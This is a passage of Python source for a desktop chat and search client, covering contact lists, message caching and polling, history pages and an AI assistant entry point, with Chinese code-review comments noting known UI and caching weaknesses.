        host = contact_badge_hosts.get(f"friend:{friend.get('phone')}")
        if host and host.winfo_exists():
            set_count_badge(host, friend.get("unread_count", 0))
    for group in groups:
        host = contact_badge_hosts.get(f"group:{group.get('id')}")
        if host and host.winfo_exists():
            set_count_badge(host, group.get("mention_count", 0))


def render_friends_ui(friends, groups=None):
    global contact_structure_signature
    if "friend_scroll" not in globals() or not _widget_exists(friend_scroll):
        return
    for w in friend_scroll.winfo_children(): w.destroy()
    contact_badge_hosts.clear()
    for f in friends:
        f_phone = f["phone"]
        f_nickname = f.get("nickname") or f_phone
        avatar = f.get("avatar", "")
        row_host = customtkinter.CTkFrame(friend_scroll, fg_color="transparent", height=54)
        row_host.pack(fill="x")
        row = ContactListRow(row_host, rest_y=5,
                             fg_color=COLOR_INPUT_BG, height=44, corner_radius=10,
                             border_width=1, border_color=COLOR_BORDER)
        open_friend = lambda p=f_phone, n=f_nickname, a=avatar, source=row: handle_friend_click(
            p, n, a, source)
        row._contact_command = open_friend
        row.place(x=8, y=5, relwidth=1.0, width=-16, height=44)
        row.attach_shadow_host(row_host)
        row.pack_propagate(False)
        contact_badge_hosts[f"friend:{f_phone}"] = row
        # 好友没有真实头像时直接让用户名按钮左对齐，不显示姓名首字、
        # 问号或空白圆形占位；有头像时仍保留真实头像。
        if str(avatar or "").strip():
            avatar_lbl = customtkinter.CTkLabel(row, text="", width=30, height=30)
            avatar_lbl.pack(side="left", padx=(3, 5))
            set_remote_avatar(avatar_lbl, avatar, 30, None)
        create_count_badge(row, f.get("unread_count", 0))
        customtkinter.CTkButton(row, text=f_nickname, height=34, corner_radius=8,
                                font=("Microsoft YaHei", 12),
                                fg_color="transparent", text_color=COLOR_TEXT_MAIN, hover_color=COLOR_HOVER_SURFACE,
                                hover_animation=False, no_surface=True, anchor="w", command=open_friend).pack(
                                    side="left", fill="x", expand=True)

    groups = groups or []
    for group in groups:
        group_id = group.get("id")
        title = f"{group.get('name', '群聊')} ({group.get('member_count', len(group.get('members', [])))}人)"
        row_host = customtkinter.CTkFrame(friend_scroll, fg_color="transparent", height=54)
        row_host.pack(fill="x")
        open_group = lambda gid=group_id, name=group.get('name', '群聊'), g=group: select_chat(
            gid, name, "group", g)
        row = ContactListRow(row_host, command=open_group, rest_y=5,
                             fg_color=COLOR_INPUT_BG, height=44, corner_radius=10,
                             border_width=1, border_color=COLOR_BORDER)
        row.place(x=8, y=5, relwidth=1.0, width=-16, height=44)
        row.attach_shadow_host(row_host)
        row.pack_propagate(False)
        contact_badge_hosts[f"group:{group_id}"] = row
        create_count_badge(row, group.get("mention_count", 0))
        customtkinter.CTkButton(row, text=title, height=34, corner_radius=8,
                                font=("Microsoft YaHei", 12), fg_color="transparent", text_color=COLOR_TEXT_MAIN,
                                hover_color=COLOR_HOVER_SURFACE, hover_animation=False, no_surface=True, anchor="w",
                                command=open_group).pack(side="left", fill="x", expand=True)
    structure = {
        "friends": [{key: value for key, value in friend.items() if key != "unread_count"} for friend in friends],
        "groups": [{key: value for key, value in group.items() if key != "mention_count"} for group in groups]
    }
    contact_structure_signature = json.dumps(structure, ensure_ascii=False, sort_keys=True)


# 桌面审阅：会话宿主、预取数据按目标类型/id 缓存，不含本机登录账号；正确清理与拦截旧请求是切号隔离的必要条件。
chat_view_cache = {}
active_chat_cache_key = None
prefetched_chat_messages = {}
prefetch_requested_keys = set()


def chat_cache_key(target_id=None, target_type=None):
    # 相同数字可能既表示好友又表示群。该键只区分当前登录内的会话，
    # 不能直接当作跨账号、跨机器的持久化标识。
    return f"{target_type or active_chat_type}:{target_id or active_chat_friend_phone}"


# 桌面审阅：每个会话永久复用一个内容宿主，切换只隐藏而不销毁；长时间打开大量会话时内存占用随缓存累积。
def get_chat_cache(key=None):
    key = key or chat_cache_key()
    cache = chat_view_cache.setdefault(key, {
        "host": None, "rows": [], "widgets": {}, "pending": {},
        "count": 0, "signature": "", "messages": []
    })
    host = cache.get("host")
    if host is None or not host.winfo_exists():
        # 每个会话拥有一个永久容器；切换时只隐藏/显示容器，不再逐条重排消息。
        host = customtkinter.CTkFrame(chat_scroll, fg_color="transparent")
        host._pack_align_top = True
        cache["host"] = host
    return cache


# 桌面审阅：多轮布局校准用于适配气泡换行后的高度；重复调度是 UI 收敛策略，不是重复拉取网络消息。
def refresh_chat_scroll_region(scroll_to_bottom=False, repeat=0):
    """同步聊天区的 Qt 内容高度，并按需滚动到最新消息。"""
    if "chat_scroll" not in globals() or not chat_scroll.winfo_exists():
        return
    try:
        chat_scroll.updateGeometry()
        content = getattr(chat_scroll, "_content", None)
        if content is not None:
            layout = content.layout()
            if layout is not None:
                layout.invalidate()
                layout.activate()
                content.setMinimumHeight(max(0, layout.sizeHint().height()))
            content.updateGeometry()
            chat_scroll.viewport().update()
        if scroll_to_bottom:
            scrollbar = chat_scroll.verticalScrollBar()
            scrollbar.setValue(scrollbar.maximum())
    except Exception:
        return
    # Qt 的嵌套气泡会分两轮提交 height-for-width；跨三个绘制周期校准，
    # 即使用户发送前正停留在旧消息处，也能可靠落到新消息。
    if repeat < 3:
        root.after(18 if repeat == 0 else 52,
                   lambda: refresh_chat_scroll_region(scroll_to_bottom, repeat + 1))


def activate_chat_cache(target_id, target_type):
    global active_chat_cache_key, last_chat_count, last_chat_signature
    for cache in chat_view_cache.values():
        host = cache.get("host")
        if host and host.winfo_exists() and host.winfo_manager():
            host.pack_forget()
    active_chat_cache_key = chat_cache_key(target_id, target_type)
    cache = get_chat_cache(active_chat_cache_key)
    cache["host"].pack(fill="x")
    last_chat_count = cache["count"]
    last_chat_signature = cache["signature"]
    chat_scroll.after_idle(lambda: refresh_chat_scroll_region(scroll_to_bottom=bool(cache["rows"])))


# 桌面审阅：每个目标首次预取成功后不再预取，失败则撤销标记允许重试；后续实时性由活动会话拉取补齐。
def prefetch_contact_messages(friends, groups, phone, session, profile):
    targets = [("friend", friend.get("phone")) for friend in friends]
    targets += [("group", group.get("id")) for group in groups]
    for target_type, target_id in targets:
        if DESKTOP_SESSION is not session:
            return
        key = chat_cache_key(target_id, target_type)
        if not target_id or key in prefetch_requested_keys:
            continue
        prefetch_requested_keys.add(key)
        try:
            response = requests.post(f"{DESKTOP_API_URL}/api/get_msg", json={
                "p1": phone, "p2": target_id, "target_id": target_id, "target_type": target_type
            }, timeout=5)
            data = _json_response(response, "预载消息失败")
            if DESKTOP_SESSION is not session:
                return
            messages = data.get("messages", [])
            after_desktop_session(session, lambda key=key, messages=messages:
                                  prefetched_chat_messages.__setitem__(key, messages))
            if profile is not None:
                profile.observe_chat(target_type, target_id, messages)
        except Exception:
            if DESKTOP_SESSION is session:
                prefetch_requested_keys.discard(key)


def select_chat(f_phone, f_nickname, target_type="friend", group_data=None):
    global active_chat_friend_phone, active_chat_friend_nickname, last_chat_count, last_chat_signature
    global active_chat_type, active_group_info
    active_chat_friend_phone = f_phone
    active_chat_friend_nickname = f_nickname
    active_chat_type = target_type
    if target_type == "group":
        cached_group = group_detail_cache.get(str(f_phone), {})
        active_group_info = dict(cached_group)
        active_group_info.update(group_data or {})
    else:
        active_group_info = None
    if target_type == "group":
        count = active_group_info.get("member_count", len(active_group_info.get("members", [])))
        chat_friend_lbl.configure(text=f"{f_nickname} ({count}人)")
        if not chat_menu_btn.winfo_manager():
            chat_menu_btn.pack(side="right")
        if not chat_mention_btn.winfo_manager():
            chat_mention_btn.pack(side="left", padx=(0, 8), before=chat_input_box)
        # 通讯录接口只返回群聊摘要；提前补取成员详情，保证按钮选择和手动输入
        # “@昵称”在发送前都能解析到真实账号。
        load_group_details(f_phone)
    else:
        chat_friend_lbl.configure(text=f"与 {f_nickname} 的会话")
        chat_menu_btn.pack_forget()
        chat_mention_btn.pack_forget()
        mention_picker_frame.pack_forget()

    activate_chat_cache(f_phone, target_type)
    prefetched = prefetched_chat_messages.pop(active_chat_cache_key, None)
    if prefetched is not None and get_chat_cache(active_chat_cache_key)["count"] == 0:
        render_chat_messages(prefetched)
    threading.Thread(target=net_pull_messages, daemon=True).start()


is_pulling_msg = False
last_chat_signature = ""


# 桌面审阅：请求开始固定目标 id/type，但账号仍读取全局；回传先检查活动目标，再把绘制延后到转场结束。
# 桌面审阅：排队绘制时没有再次携带目标校验，切会话或切账号后迟到数据可能进入当前缓存。
def net_pull_messages():
    global is_pulling_msg
    if not active_chat_friend_phone or is_pulling_msg:
        return
    target_id, target_type = active_chat_friend_phone, active_chat_type
    session, phone, profile = DESKTOP_SESSION, CURRENT_PHONE, desktop_personalization
    is_pulling_msg = True
    try:
        response = requests.post(f"{DESKTOP_API_URL}/api/get_msg",
                                 json={"p1": phone, "p2": target_id,
                                       "target_id": target_id, "target_type": target_type}, timeout=5)
        data = _json_response(response, "读取消息失败")
        messages = data.get("messages", [])
        if DESKTOP_SESSION is not session:
            return
        if profile is not None:
            profile.observe_chat(target_type, target_id, messages)
        requests.post(f"{DESKTOP_API_URL}/api/mark_read", json={
            "phone": phone, "target_id": target_id, "target_type": target_type
        }, timeout=5)

        def current():
            return (DESKTOP_SESSION is session and active_chat_friend_phone == target_id
                    and active_chat_type == target_type)

        def _render_if_current():
            if current():
                run_after_animation(lambda: render_chat_messages(messages) if current() else None)
                refresh_friends_list()
        root.after(0, _render_if_current)
    except Exception:
        pass
    finally:
        is_pulling_msg = False


# 桌面审阅：旧消息没有 id 时用序号与内容生成标识；内容原地变化就会产生新标识，不能当作稳定服务器主键。
def _cached_message_id(message, index):
    if message.get("id"):
        return str(message["id"])
    stable = json.dumps({"index": index, "message": message}, ensure_ascii=False, sort_keys=True)
    return "legacy:" + hashlib.sha256(stable.encode("utf-8")).hexdigest()


# 桌面审阅：按消息 id 更新已有文本，再从旧 count 继续追加；当前实现未对消失的 id 删除控件，也不重建中间替换的消息。
# 桌面审阅：已有气泡仅处理 text/ai_typing 的正文变更，服务端 recalled 墓碑不会替换旧正文，需要另行修复兼容逻辑。
def render_chat_messages(messages):
    # 先按消息 ID 找已存在的控件，再比内容摘要。若新增消息样式依赖额外字段，
    # 同步检查 _chat_message_digest 与气泡局部刷新，否则初次显示正常、后续修改不生效。
    global last_chat_count, last_chat_signature
    cache = get_chat_cache(active_chat_cache_key or chat_cache_key())
    signature = hashlib.sha256(json.dumps(messages, ensure_ascii=False, sort_keys=True).encode("utf-8")).hexdigest()

    # AI 的“正在哈气中”以及其他服务端原地更新，只修改现有标签，不重建整页消息。
    for index, message in enumerate(messages):
        message_id = _cached_message_id(message, index)
        widget_info = cache["widgets"].get(message_id)
        if not widget_info:
            continue
        digest = _chat_message_digest(message)
        if digest == widget_info.get("digest"):
            continue
        body = widget_info.get("body")
        message_type = message.get("type", "text")
        if message_type == "recalled" and _widget_exists(widget_info.get("bubble")):
            bubble = widget_info["bubble"]
            for child in bubble.winfo_children():
                child.destroy()
            bubble.setContextMenuPolicy(Qt.ContextMenuPolicy.DefaultContextMenu)
            body = customtkinter.CTkLabel(bubble, text=message.get("msg") or "撤回了一条消息",
                                          font=FONT_SUB, text_color=COLOR_TEXT_SUB)
            _pack_chat_bubble_content(bubble, body)
            widget_info["body"] = body
        elif body and body.winfo_exists() and message_type in ("text", "ai_typing"):
            if message_type == "ai_typing":
                body.configure(text="正在哈气中…", text_color=COLOR_BLUE_BTN,
                               font=("Microsoft YaHei", 13, "italic"))
            else:
                body.configure(text=message.get("msg", ""), text_color=COLOR_TEXT_MAIN, font=FONT_MAIN)
        widget_info.update({"digest": digest, "type": message_type})

    if signature == cache["signature"]:
        last_chat_count, last_chat_signature = cache["count"], cache["signature"]
        if (active_chat_cache_key or chat_cache_key()) == active_chat_cache_key:
            chat_scroll.after_idle(lambda: refresh_chat_scroll_region(scroll_to_bottom=False))
        return

    start_index = min(cache["count"], len(messages))
    for index in range(start_index, len(messages)):
        message = messages[index]
        message_id = _cached_message_id(message, index)
        if message_id in cache["widgets"]:
            continue
        is_me = (message.get("sender") == CURRENT_PHONE)
        display_name = CURRENT_NICKNAME if is_me else (
            message.get("sender_name") if active_chat_type == "group" else active_chat_friend_nickname)
        row_frame = customtkinter.CTkFrame(cache["host"], fg_color="transparent")
        row_frame.pack(fill="x", pady=5)
        bubble_color = _soft_theme_tint(COLOR_BLUE_BTN) if is_me else COLOR_MUTED_SURFACE
        msg_container = customtkinter.CTkFrame(row_frame, fg_color="transparent")
        row_frame.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Fixed)
        msg_container.setSizePolicy(QSizePolicy.Policy.Preferred, QSizePolicy.Policy.Fixed)
        msg_container.pack(side="right" if is_me else "left", padx=10)
        customtkinter.CTkLabel(msg_container, text=display_name, font=("Microsoft YaHei", 10),
                               text_color=COLOR_TEXT_SUB).pack(anchor="e" if is_me else "w", padx=8,
                                                               pady=(0, 2))
        bubble = customtkinter.CTkFrame(msg_container, fg_color=bubble_color, corner_radius=12, border_width=1,
                                        border_color=COLOR_BORDER)
        bubble.setSizePolicy(QSizePolicy.Policy.Preferred, QSizePolicy.Policy.Fixed)
        bubble.pack(anchor="e" if is_me else "w")
        message_type = message.get("type", "text")
        body = None
        if message_type == "ai_typing":
            body = ChatTextLabel(bubble, text="正在哈气中…", text_color=COLOR_BLUE_BTN,
                                 font=("Microsoft YaHei", 13, "italic"))
            _pack_chat_bubble_content(bubble, body)
        elif message_type == "image" and message.get("media_url"):
            body = customtkinter.CTkLabel(bubble, text="图片加载中...", text_color=COLOR_TEXT_SUB,
                                          width=220, height=140)
            _pack_chat_bubble_content(bubble, body, 8, 8)
            set_chat_image(body, message.get("media_url"))
        elif message_type in ("audio", "video", "file") and isinstance(message.get("attachment"), dict):
            media_name = attachment_filename(message["attachment"])
            body = customtkinter.CTkButton(
                bubble, text=f"保存 · {media_name[:45]}", font=FONT_SUB,
                fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                command=lambda record=message: save_desktop_attachment(record))
            _pack_chat_bubble_content(bubble, body, 8, 8)
        elif message_type == "share" and isinstance(message.get("share_data"), dict):
            shared = message.get("share_data")
            share_card = customtkinter.CTkFrame(bubble, fg_color=COLOR_INPUT_BG, corner_radius=8,
                                                border_width=1, border_color=COLOR_BORDER)
            _set_pack_content_margins(share_card, left=12, top=8, right=12, bottom=8)
            _pack_chat_bubble_content(bubble, share_card, 8, 8)
            customtkinter.CTkLabel(share_card, text="分享记录", font=("Microsoft YaHei", 11, "bold"),
                                   text_color=COLOR_BLUE_BTN, anchor="w").pack(fill="x", pady=(0, 2))
            customtkinter.CTkLabel(share_card, text=str(shared.get("title", "未命名记录")), font=FONT_MAIN,
                                   text_color=COLOR_TEXT_MAIN, wraplength=280, justify="left").pack(
                fill="x", pady=(0, 4))
            shared_content = shared.get("content") or shared.get("summary") or shared.get("url", "")
            customtkinter.CTkLabel(share_card, text=str(shared_content)[:2400], font=FONT_SUB,
                                   text_color=COLOR_TEXT_SUB, wraplength=280, justify="left").pack(
                fill="x")
            kind = shared.get("kind")
            if kind == "anime_subject":
                from jimi_anime_card import anime_card
                if card := anime_card(shared):
                    customtkinter.CTkButton(
                        share_card, text="观看", height=32, font=FONT_SUB,
                        command=lambda ref=card: open_desktop_anime(
                            ref["subject_id"], ref.get("episode_id"), ref["title"])).pack(anchor="w", pady=(6, 0))
            elif kind == "oxygen_post":
                post_id = str(shared.get("post_id") or "")
                if re.fullmatch(r"[1-9][0-9]{0,18}", post_id):
                    customtkinter.CTkButton(
                        share_card, text="查看帖子", height=32, font=FONT_SUB,
                        command=lambda identifier=post_id: open_desktop_oxygen_post(identifier)).pack(anchor="w", pady=(6, 0))
        else:
            body = ChatTextLabel(bubble, text=message.get("msg", ""), text_color=COLOR_TEXT_MAIN, font=FONT_MAIN)
            _pack_chat_bubble_content(bubble, body)
        bind_desktop_recall(bubble, message, active_chat_friend_phone, active_chat_type)
        widget_info = {"row": row_frame, "bubble": bubble, "body": body, "type": message_type,
                       "digest": _chat_message_digest(message), "status": "server"}
        cache["rows"].append(row_frame)
        cache["widgets"][message_id] = widget_info

    cache["count"] = len(messages)
    cache["signature"] = signature
    cache["messages"] = messages
    last_chat_count, last_chat_signature = cache["count"], cache["signature"]
    chat_scroll.after(18, lambda: refresh_chat_scroll_region(scroll_to_bottom=True))


# 桌面审阅：仅当前聊天页可见、已有目标且无转场时发起轮询；隐藏到其他页面仍保留定时链，下一次会重新检查条件。
def poll_chat_messages():
    if (CURRENT_PHONE and globals().get("social_frame") is current_frame
            and active_chat_friend_phone and not is_animating):
        threading.Thread(target=net_pull_messages, daemon=True).start()
    root.after(1500, poll_chat_messages)


# 桌面审阅：聊天图片整包下载、PIL 解码后保留显示对象引用；这里没有独立下载字节预算或缓存驱逐。
def set_chat_image(label, media_url):
    url = absolute_media_url(media_url)

    def _load():
        try:
            response = requests.get(url, timeout=15)
            response.raise_for_status()
            pil_image = Image.open(io.BytesIO(response.content)).convert("RGB")
            pil_image.thumbnail((260, 190), Image.Resampling.LANCZOS)
            image = customtkinter.CTkImage(light_image=pil_image, dark_image=pil_image,
                                           size=(pil_image.width, pil_image.height))
            remote_image_refs.append(image)
            root.after(0, lambda: label.configure(text="", image=image, width=pil_image.width,
                                                   height=pil_image.height) if label.winfo_exists() else None)
        except Exception:
            root.after(0, lambda: label.configure(text="图片加载失败") if label.winfo_exists() else None)

    threading.Thread(target=_load, daemon=True).start()


def update_announcement_text(text):
    """广播卡片高度随换行后的实际文本高度伸缩。"""
    if "announce_lbl" not in globals() or not _widget_exists(announce_lbl):
        return
    announce_lbl.configure(text=str(text))
    required_height = max(44, announce_lbl.height() + 20)
    announce_card.setFixedHeight(required_height)
    announce_card.updateGeometry()
    parent = announce_card.parentWidget()
    if parent is not None and parent.layout() is not None:
        parent.layout().invalidate()
        parent.layout().activate()


def fetch_announcement():
    while not APP_STOP_EVENT.is_set():
        try:
            resp = requests.get(f"{DESKTOP_API_URL}/api/announcement", timeout=5)
            if resp.status_code == 200:
                txt = resp.json().get("text", "").strip()
                if txt:
                    root.after(0, lambda t=txt: update_announcement_text(f"系统广播：{t}")
                               if "announce_lbl" in globals() and _widget_exists(announce_lbl) else None)
        except Exception:
            pass
        APP_STOP_EVENT.wait(10)


def click_and_record(url, title):
    record = {"title": title, "url": url}
    if record not in history_list:
        history_list.append(record)
        mark_history_changed()
        save_history()
    webbrowser.open(url)


# 桌面审阅：历史渲染按批挂入根窗口计时器；取消只撤销已知任务编号，不会自动使已发出的异步回调失效。
def cancel_history_rendering():
    global history_render_job
    if history_render_job is not None:
        try:
            root.after_cancel(history_render_job)
        except Exception:
            pass
        history_render_job = None


def mark_history_changed(view_is_synced=False):
    """记录列表结构变化；仅在确有变化时才允许历史页重建。"""
    global history_data_revision, history_view_revision
    history_data_revision += 1
    if view_is_synced:
        history_view_revision = history_data_revision
    elif "history_scroll" in globals() and history_scroll.winfo_exists():
        # 数据通常在其他页面产生，趁历史页隐藏时把缓存悄悄更新好。
        run_after_animation(render_history_view)


def show_empty_history():
    for widget in history_scroll.winfo_children():
        widget.destroy()
    empty_height = max(360, history_scroll.height() - 16)
    empty_state = customtkinter.CTkFrame(
        history_scroll, height=empty_height, fg_color="transparent")
    empty_state.pack(fill="both", expand=True)
    customtkinter.CTkLabel(
        empty_state, text="暂无搜索记录", text_color=COLOR_TEXT_SUB,
        font=FONT_MAIN, anchor="center").pack(expand=True, fill="both", anchor="center")
    clear_history_btn.configure(state="disabled")


# 桌面审阅：单条删除同步修改历史列表和对应卡片；视图版本随之标记已同步，避免马上重建整页。
def delete_record(record_item, record_card=None):
    if record_item in history_list:
        history_list.remove(record_item)
        save_history()
        # 只移除当前卡片，不再销毁并重建整个列表，避免短暂空屏。
        if record_card is not None and record_card.winfo_exists():
            record_card.destroy()
        mark_history_changed(view_is_synced=True)
        if not history_list:
            cancel_history_rendering()
            show_empty_history()


# 桌面审阅：清空历史需五秒内再次点击，先取消后续分批绘制再清列表/文件；这是本机全部历史，不仅当前账号。
def clear_history():
    if not history_list:
        return
    if getattr(clear_history, "confirm_until", 0) < time.time():
        clear_history.confirm_until = time.time() + 5
        clear_history_btn.configure(text="再次点击确认")
        root.after(5000, lambda: clear_history_btn.configure(text="清空记录")
                   if clear_history_btn.winfo_exists() else None)
        return
    clear_history.confirm_until = 0
    clear_history_btn.configure(text="清空记录")
    cancel_history_rendering()
    history_list.clear()
    save_history()
    show_empty_history()
    mark_history_changed(view_is_synced=True)


def open_ai_history(record_item, source_widget=None):
    history_detail_title_lbl.configure(text=record_item.get("title", "AI 聊天记录"))
    history_detail_textbox.configure(state="normal")
    history_detail_textbox.delete("0.0", "end")

    messages = record_item.get("messages", [])
    if not messages:
        history_detail_textbox.insert("end", "这条记录由旧版本创建，当时尚未保存完整对话内容。")
    else:
        for message in messages:
            role = message.get("role")
            content = str(message.get("content", "")).strip()
            if not content:
                continue
            speaker = f"用户（{CURRENT_NICKNAME}）" if role == "user" else "基米助手"
            history_detail_textbox.insert("end", f"{speaker}\n{content}\n\n")

    history_detail_textbox.configure(state="disabled")
    history_detail_textbox.yview_moveto(0)
    navigate_to(history_detail_frame, source_widget=source_widget)


def open_desktop_web_search():
    if not CURRENT_PHONE or not desktop_feature_enabled("web_search"):
        return
    try:
        address = DesktopLibrary(USER_DATA_DIR, CURRENT_PHONE).search_url(home_search_box.get())
    except ValueError as exc:
        show_inline_status(home_warning_lbl, str(exc), True)
        return
    webbrowser.open(address)
    if desktop_personalization is not None:
        desktop_personalization.record("search", home_search_box.get())


def save_desktop_search_result(title, url):
    if not CURRENT_PHONE or not desktop_feature_enabled("favorites"):
        return
    try:
        new = DesktopLibrary(USER_DATA_DIR, CURRENT_PHONE).add_favorite(title, url)
    except (ValueError, OSError) as exc:
        QMessageBox.warning(root, "收藏", str(exc))
        return
    if new and desktop_personalization is not None:
        desktop_personalization.record("favorite", title)
    QMessageBox.information(root, "收藏", "已添加到收藏" if new else "这条结果已在收藏中")


def do_search(event=None):
    if not desktop_feature_enabled("local_search"):
        return
    keyword = home_search_box.get()
    if keyword == "":
        home_warning_lbl.configure(text="请输入要搜索的内容")
        root.after(2500, lambda: home_warning_lbl.configure(text=""))
        return
    if desktop_personalization is not None:
        desktop_personalization.record("search", keyword)

    search_record = next((item for item in history_list
                          if isinstance(item, dict) and item.get("type", "search") == "search"
                          and (item.get("query") == keyword or item.get("title") == f"搜索：{keyword}")), None)
    if search_record is None:
        search_record = {"type": "search", "title": f"搜索：{keyword}", "url": "搜索记录",
                         "query": keyword, "results": []}
        history_list.append(search_record)
    else:
        search_record.update({"type": "search", "query": keyword, "results": []})
    mark_history_changed()

    for widget in results_scroll.winfo_children(): widget.destroy()
    found = False

    for keys, url_list in video_db.items():
        if keyword in keys:
            found = True
            res_title_lbl.configure(text=f"找到 {len(url_list)} 个结果")
            for i, url in enumerate(url_list):
                record_title = f"{keyword} · 结果 {i + 1}"
                search_record["results"].append({"title": record_title, "url": url})
                card = customtkinter.CTkFrame(results_scroll, fg_color=COLOR_BG_BASE, corner_radius=12, height=64,
                                              border_width=1, border_color=COLOR_BORDER)
                card.pack(fill="x", pady=6, padx=10)
                card.pack_propagate(False)
                customtkinter.CTkLabel(card, text=record_title, font=FONT_MAIN, text_color=COLOR_TEXT_MAIN,
                                       anchor="w").pack(side="left", padx=20)
                customtkinter.CTkButton(card, text="链接", width=65, height=34, corner_radius=8,
                                        fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER, text_color=COLOR_WHITE,
                                        font=FONT_BTN,
                                        command=lambda u=url, t=record_title: click_and_record(u, t)).pack(side="right",
                                                                                                           padx=15)
                if desktop_feature_enabled("favorites"):
                    customtkinter.CTkButton(card, text="收藏", width=65, height=34, corner_radius=8, font=FONT_BTN,
                                           fg_color=COLOR_BG_BASE, text_color=COLOR_BLUE_BTN,
                                           hover_color=COLOR_HOVER_SURFACE, border_width=1, border_color=COLOR_BORDER,
                                           command=lambda t=record_title, u=url: save_desktop_search_result(t, u)).pack(
                        side="right", padx=(8, 0))
            break

    if not found:
        res_title_lbl.configure(text="没有找到结果")
        customtkinter.CTkLabel(results_scroll, text="暂时没有找到相关内容", text_color=COLOR_TEXT_SUB,
                               font=FONT_MAIN, anchor="center").pack(
            fill="x", pady=50, anchor="center")

    save_history()

    if current_frame != results_frame:
        navigate_to(results_frame, source_widget=home_search_box)


# 桌面审阅：用数据/视图修订号复用历史页，必要时每次创建六张卡片并让出事件循环；items 快照与后续数据变更需保持一致。
def render_history_view():
    global history_render_job, history_view_revision

    # 数据没有变化时保留现有控件和滚动位置，避免每次切页都出现空白和重建卡顿。
    if history_view_revision == history_data_revision:
        return

    cancel_history_rendering()
    for widget in history_scroll.winfo_children():
        widget.destroy()

    history_view_revision = history_data_revision
    clear_history_btn.configure(state="normal" if history_list else "disabled")

    if len(history_list) == 0:
        show_empty_history()
        return

    items = list(reversed(history_list))
    loading_hint = customtkinter.CTkLabel(history_scroll, text="正在整理搜索记录…", text_color=COLOR_TEXT_SUB,
                                          font=FONT_SUB)
    loading_hint.pack(pady=50)

    def render_batch(start_index=0):
        global history_render_job
        if not history_scroll.winfo_exists():
            history_render_job = None
            return

        if is_animating:
            history_render_job = root.after(ANIMATION_INTERVAL_MS, lambda: render_batch(start_index))
            return

        if start_index == 0 and loading_hint.winfo_exists():
            loading_hint.destroy()

        # 分批创建卡片，把控制权及时交还给主循环，记录再多也不阻塞动效。
        for item in items[start_index:start_index + 6]:
            card = customtkinter.CTkFrame(history_scroll, fg_color=COLOR_BG_BASE, corner_radius=12, height=72,
                                          border_width=1, border_color=COLOR_BORDER)
            card.pack(fill="x", pady=6, padx=10)
            card.pack_propagate(False)

            text_area = customtkinter.CTkFrame(card, fg_color="transparent")
            text_area.pack(side="left", fill="both", expand=True, padx=20, pady=12)
            customtkinter.CTkLabel(text_area, text=item.get("title", "未命名记录"), font=FONT_MAIN,
                                   text_color=COLOR_TEXT_MAIN, anchor="w").pack(fill="x")
            customtkinter.CTkLabel(text_area, text=item.get("url", "搜索记录"), font=FONT_SUB,
                                   text_color=COLOR_TEXT_SUB, anchor="w").pack(fill="x")

            action_area = customtkinter.CTkFrame(card, fg_color="transparent")
            action_area.pack(side="right", padx=15)

            customtkinter.CTkButton(action_area, text="分享", width=56, height=34, corner_radius=8,
                                    fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                                    text_color=COLOR_WHITE, font=FONT_BTN,
                                    command=lambda i=item, c=card: open_share_picker(i, c)).pack(side="left", padx=4)

            del_btn = customtkinter.CTkButton(action_area, text="移除", width=60, height=34, corner_radius=8,
                                              fg_color="transparent", text_color="#EF4444",
                                              hover_color=COLOR_DANGER_HOVER,
                                              font=FONT_BTN, command=lambda i=item, c=card: delete_record(i, c))
            del_btn.pack(side="left", padx=5)

            record_url = str(item.get("url", ""))
            is_ai_record = item.get("type") == "ai_chat" or record_url.startswith("AI")
            if record_url.startswith("http"):
                customtkinter.CTkButton(action_area, text="转跳", width=60, height=34, corner_radius=8,
                                        fg_color=COLOR_INPUT_BG, hover_color=COLOR_HOVER_SURFACE,
                                        text_color=COLOR_BLUE_BTN,
                                        border_width=1, border_color=COLOR_BORDER, font=FONT_BTN,
                                        command=lambda u=record_url: webbrowser.open(u)).pack(side="left", padx=5)
            elif is_ai_record:
                open_record = lambda _event=None, i=item, c=card: open_ai_history(i, c)
                card.bind("<Button-1>", open_record)
                text_area.bind("<Button-1>", open_record)
                customtkinter.CTkButton(action_area, text="查看", width=60, height=34, corner_radius=8,
                                        fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER, text_color=COLOR_WHITE,
                                        font=FONT_BTN,
                                        command=open_record).pack(side="left",
                                                                                                       padx=5)

        next_index = start_index + 6
        if next_index < len(items):
            history_render_job = root.after(8, lambda: render_batch(next_index))
        else:
            history_render_job = None

    # 先让页面转场完整落位，再开始填充长列表，避免布局计算抢占动画帧。
    history_render_job = root.after_idle(render_batch)


def open_history():
    if not desktop_feature_enabled("history"):
        return
    # 页面切换与数据同步分离；通常这里只会复用已经预渲染好的历史页。
    navigate_to(history_frame)
    run_after_animation(render_history_view)


# 桌面审阅：新 AI 会话立即写入历史并替换全局上下文；请求未结束前仍需防止其他入口重设同一组全局状态。
desktop_ai_service = None
desktop_ai_pending = None
desktop_ai_origin = None
desktop_ai_context_files = []


def get_desktop_ai():
    global desktop_ai_service
    if not CURRENT_PHONE or DESKTOP_SESSION is None:
        raise ValueError("请先登录")
    session = DESKTOP_SESSION
    if desktop_ai_service is None or desktop_ai_service[0] is not session:
        from jimi_desktop_ai import DesktopAI
        desktop_ai_service = (session, DesktopAI(USER_DATA_DIR, CURRENT_PHONE, DESKTOP_API_URL,
            still_current=lambda: DESKTOP_SESSION is session and desktop_feature_enabled("ai_search")))
    return desktop_ai_service[1]


def open_desktop_ai_preferences():
    if not desktop_feature_enabled("ai_model"):
        return
    try:
        from jimi_desktop_ai import show_desktop_ai_preferences
        show_desktop_ai_preferences(root, get_desktop_ai())
    except (ValueError, OSError, RuntimeError) as exc:
        QMessageBox.warning(root, "AI 模型", str(exc))


def open_desktop_assistant(prompt=""):
    global ai_chat_context, current_ai_history_record, desktop_ai_context_files, desktop_ai_origin
    if not (desktop_oxygen_active() and desktop_feature_enabled("oxygen_assistant")
            and desktop_feature_enabled("ai_search")) or desktop_ai_pending:
        return
    desktop_ai_origin = "assistant"
    ai_page_title.configure(text="小基米")
    current_ai_history_record = None
    ai_chat_context = [{"role": "system", "content": jimi_system_prompt()}]
    desktop_ai_context_files = []
    ai_attachment_button.configure(text="附件 · Plus")
    ai_textbox.configure(state="normal")
    ai_textbox.delete("0.0", "end")
    ai_textbox.insert("end", "有什么我能帮你的吗？")
    ai_textbox.configure(state="disabled")
    ai_followup_box.delete(0, "end")
    if prompt:
